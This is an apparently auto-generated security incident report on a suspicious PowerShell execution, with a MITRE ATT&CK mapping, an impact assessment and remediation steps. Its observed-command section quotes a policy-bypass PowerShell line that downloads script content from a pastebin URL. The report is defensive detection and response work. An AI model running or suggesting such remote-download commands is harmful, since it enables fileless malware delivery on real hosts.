# Security Incident Report

**Generated:** 2026-02-07 17:15:00

---

## 1. Incident Summary

A **suspicious PowerShell execution** was detected (process: **powershell.exe**). The command line contained indicators commonly abused in living-off-the-land attacks (e.g. encoded execution, policy bypass, or remote script download). This may indicate attempted execution of malicious code without dropping files.

---

## 2. Observed PowerShell Command

```
powershell -ep Bypass -c "(New-Object Net.WebClient).DownloadString('https://pastebin.com/raw/x')"
```

---

## 3. Why This Behavior Is Suspicious

- Use of **-enc** or **ExecutionPolicy Bypass** is often used to run hidden or unsigned scripts.
- **IEX** (Invoke-Expression) and **DownloadString** are frequently used to run payloads directly from the internet without writing files to disk.
- Legitimate administrative use of these options is possible; correlation with other alerts and asset context is recommended.

---

## 4. MITRE ATT&CK Mapping

- **Technique ID:** T1059.001
- **Technique Name:** Command and Scripting Interpreter: PowerShell
- **Tactic:** Execution
- **Description:** Adversaries may abuse PowerShell to execute malicious payloads. Use of -enc, Bypass, IEX, or DownloadString is commonly associated with fileless execution and living-off-the-land attacks.

---

## 5. Impact Assessment

- **Severity:** High
- **Risk:** Execution of arbitrary code, possible malware deployment or credential theft.
- **Scope:** Host where PowerShell was executed; check for follow-on activity (new processes, network connections).

---

## 6. Remediation Recommendations

1. **Immediate:** Isolate the affected host if lateral movement or data exfiltration is suspected.
2. **Investigation:** Identify the user/session that ran the command and whether it was scripted or interactive.
3. **Hardening:** Restrict PowerShell usage via application control or constrained language mode where appropriate.
4. **Monitoring:** Enable script block logging and retain process creation logs (e.g. Sysmon) for PowerShell.
5. **Review:** Search for other occurrences of the same command or similar patterns on the network.
